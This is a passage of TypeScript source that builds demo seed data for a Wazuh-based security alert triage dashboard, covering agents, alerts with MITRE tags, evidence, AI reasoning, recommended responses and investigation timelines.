          rec(`${input.id}-for`, "collect_forensics", "Preserve host evidence", "Capture memory, process tree and relevant logs before remediating.", "Affected host", "low"),
          rec(`${input.id}-esc`, "escalate", "Hand off to the on-call responder", "Escalate with the AI assessment and linked evidence attached.", "On-call responder", "low"),
        ];
      } else {
        list = [
          rec(`${input.id}-esc`, "escalate", "Escalate for remediation", "Assign an owner to confirm and remediate the finding.", "On-call responder", "low"),
          rec(`${input.id}-for`, "collect_forensics", "Preserve relevant logs", "Export the supporting telemetry before retention rolls over.", "Affected host", "low"),
        ];
      }
    } else if (input.verdict === "suspicious") {
      list = [
        rec(`${input.id}-esc`, "escalate", "Confirm with the owning team", "Ask the system owner whether this activity is expected before containing.", "Owning team", "low"),
        rec(`${input.id}-for`, "collect_forensics", "Preserve supporting telemetry", "Export the events referenced in the assessment.", "Affected host", "low"),
      ];
    }
  }
  return list.map((item) => {
    if (!decided) return item;
    if (input.status === "dismissed") {
      return { ...item, status: "rejected", result: "Dismissed by the analyst during triage.", decidedBy: "Maya Chen" };
    }
    const automated = ["isolate_host", "block_ip", "disable_user", "kill_process", "close_alert"].includes(item.kind);
    return {
      ...item,
      status: automated ? "executed" : "approved",
      result: automated
        ? "Completed while the alert was being resolved (demo action log)."
        : "Completed manually while resolving the alert (demo action log).",
      decidedBy: input.id === "ALT-7020" || input.id === "ALT-7021" || input.id === "ALT-7025" || input.id === "ALT-7030" || input.id === "ALT-7033" ? "Daniel Okafor" : "Maya Chen",
    };
  });
}

const EVIDENCE_KIND_BY_TACTIC: Record<string, EvidenceKind> = {
  "Credential Access": "auth",
  "Privilege Escalation": "auth",
  "Initial Access": "network",
  "Execution": "process",
  "Persistence": "process",
  "Defense Evasion": "file",
  "Reconnaissance": "network",
  "Collection": "process",
  "Impact": "file",
  "Command and Control": "network",
  "Discovery": "rule",
};

export function buildSeedData(now: Date = new Date()): SeedData {
  const base = now.getTime();
  const iso = (minutesAgo: number) => new Date(base - minutesAgo * 60_000).toISOString();
  const isoAgo = (minutesAgo: number) => iso(minutesAgo);

  const agents: WazuhAgent[] = AGENT_ROWS.map((row) => ({
    id: row.id,
    name: row.name,
    ip: row.ip,
    os: row.os,
    version: row.version,
    status: row.status,
    groups: row.groups,
    lastSeen: iso(row.lastSeenMin),
    nodeName: row.nodeName,
    registeredAt: iso(row.registeredDays * 24 * 60),
  }));
  const agentById = new Map(agents.map((agent) => [agent.id, agent]));

  const alerts: AlertDetail[] = ALERT_SPECS.map((spec) => {
    const agent = agentById.get(spec.agentId)!;
    const timestamp = iso(spec.minutesAgo);
    const description = spec.description ?? spec.title;
    const mitre: MitreTag[] = [
      { tactic: spec.tactic, technique: spec.technique, id: spec.techniqueId },
    ];
    const isTriaged = spec.verdict !== "untriaged";
    const summary = isTriaged ? (spec.summary ?? description) : null;

    let evidence: EvidenceItem[];
    if (spec.evidence) {
      evidence = spec.evidence.map((item) => ({
        ...item,
        timestamp: item.timestamp.startsWith("AGO:")
          ? iso(Number(item.timestamp.slice(4)))
          : item.timestamp,
      }));
    } else {
      const kind = spec.kind ?? EVIDENCE_KIND_BY_TACTIC[spec.tactic] ?? "rule";
      const generated = [
        {
          minutesAgo: spec.minutesAgo + 2,
          kind: "rule" as EvidenceKind,
          title: "Baseline and context check",
          detail: spec.context ?? "No matching baseline or allow-list entry was found for this activity.",
          source: "Sable context · baseline",
        },
        {
          minutesAgo: spec.minutesAgo + 1,
          kind,
          title: spec.telemetryTitle ?? "Supporting telemetry",
          detail: spec.telemetry ?? description,
          source: `Wazuh telemetry · ${agent.name}`,
        },
        {
          minutesAgo: spec.minutesAgo,
          kind,
          title: spec.title,
          detail: description,
          source: `Wazuh rule ${spec.ruleId} · ${agent.name}`,
        },
      ].sort((a, b) => b.minutesAgo - a.minutesAgo);
      evidence = generated.map((item, index) => ({
        id: `E${index + 1}`,
        timestamp: iso(item.minutesAgo),
        kind: item.kind,
        title: item.title,
        detail: item.detail,
        source: item.source,
      }));
    }

    let reasoning: AiReasoning[] = [];
    if (isTriaged) {
      if (spec.reasoning) {
        reasoning = spec.reasoning.map((text, index) => ({
          text,
          evidenceIds: evidence.slice(0, Math.min(evidence.length, index + 2)).map((item) => item.id),
        }));
      } else {
        reasoning = [
          { text: spec.telemetry ?? description, evidenceIds: [evidence[1]?.id ?? "E1", evidence[2]?.id ?? "E1"].filter(Boolean) },
          { text: spec.context ?? "Checked against 30 days of baseline activity for this agent.", evidenceIds: [evidence[0]?.id ?? "E1", evidence[1]?.id ?? "E1"].filter(Boolean) },
        ];
      }
    }

    let recommendations: Recommendation[] = [];
    if (spec.recs) {
      recommendations = spec.recs.map((item) => rec(item.id, item.kind, item.title, item.description, item.target, item.risk));
    } else if (!spec.noDefaultRecs && isTriaged) {
      recommendations = applyDecisionState([], {
        id: spec.id,
        status: spec.status,
        verdict: spec.verdict,
        severity: spec.severity,
        hasSrcIp: Boolean(spec.extraRaw?.srcip),
      });
    } else if (spec.noDefaultRecs) {
      recommendations = [];
    }

    if (recommendations.length > 0 && (spec.status === "resolved" || spec.status === "dismissed")) {
      const decided = recommendations.map((item) => {
        if (spec.status === "dismissed") {
          return { ...item, status: "rejected" as const, result: "Dismissed by the analyst during triage.", decidedBy: "Maya Chen" };
        }
        const automated = ["isolate_host", "block_ip", "disable_user", "kill_process", "close_alert"].includes(item.kind);
        return {
          ...item,
          status: automated ? ("executed" as const) : ("approved" as const),
          result: automated
            ? "Completed while the alert was being resolved (demo action log)."
            : "Completed manually while resolving the alert (demo action log).",
          decidedBy: ["ALT-7020", "ALT-7021", "ALT-7030", "ALT-7033"].includes(spec.id) ? "Daniel Okafor" : "Maya Chen",
        };
      });
      recommendations = decided;
    }

    const raw: Record<string, unknown> = {
      id: spec.id,
      "@timestamp": timestamp,
      rule: {
        id: spec.ruleId,
        level: spec.ruleLevel,
        description: spec.title,
        groups: spec.groups,
        mitre: { id: [spec.techniqueId], tactic: [spec.tactic], technique: [spec.technique] },
      },
      agent: { id: agent.id, name: agent.name, ip: agent.ip },
      data: spec.extraRaw ?? {},
      full_log: spec.telemetry ?? `${spec.title} on ${agent.name}`,
      decoder: { name: spec.groups[spec.groups.length - 1] ?? "wazuh" },
      location: spec.agentId === "011" ? "EventChannel" : "/var/log/syslog",
      _demo: true,
    };

    return {
      id: spec.id,
      title: spec.title,
      description,
      severity: spec.severity,
      verdict: isTriaged ? spec.verdict : "untriaged",
      confidence: isTriaged ? (spec.confidence ?? null) : null,
      summary,
      reasoning,
      evidence,
      recommendations,
      status: spec.status,
      agentId: agent.id,
      agentName: agent.name,
      agentIp: agent.ip,
      ruleId: spec.ruleId,
      ruleLevel: spec.ruleLevel,
      ruleGroups: spec.groups,
      mitre,
      timestamp,
      assignee: spec.assignee ?? null,
      caseId: spec.caseId ?? null,
      source: "demo",
      raw,
      pendingActions: recommendations.filter((item) => item.status === "pending").length,
      evidenceCount: evidence.length,
      updatedAt: iso(Math.max(0, spec.minutesAgo - 1)),
    };
  });

  const alertsByCase = new Map<string, AlertDetail[]>();
  for (const alert of alerts) {
    if (!alert.caseId) continue;
    const list = alertsByCase.get(alert.caseId) ?? [];
    list.push(alert);
    alertsByCase.set(alert.caseId, list);
  }

  const investigations: InvestigationDetail[] = INVESTIGATION_ROWS.map((row) => {
    const caseAlerts = alertsByCase.get(row.id) ?? [];
    const sorted = [...caseAlerts].sort(
      (a, b) => new Date(a.timestamp).getTime() - new Date(b.timestamp).getTime(),
    );
    return {
      ...row,
      createdAt: isoAgo(Number(row.createdAt.slice(4))),
      updatedAt: isoAgo(Number(row.updatedAt.slice(4))),
      alertCount: caseAlerts.length,
      alerts: caseAlerts,
      timeline: sorted.map((alert) => ({
        id: `${alert.id}-timeline`,
        timestamp: alert.timestamp,
        title: alert.title,
        detail: alert.summary ?? alert.description,
        severity: alert.severity,
        alertId: alert.id,
        verdict: alert.verdict,
      })),
    };
  });

  return { agents, alerts, investigations };
}
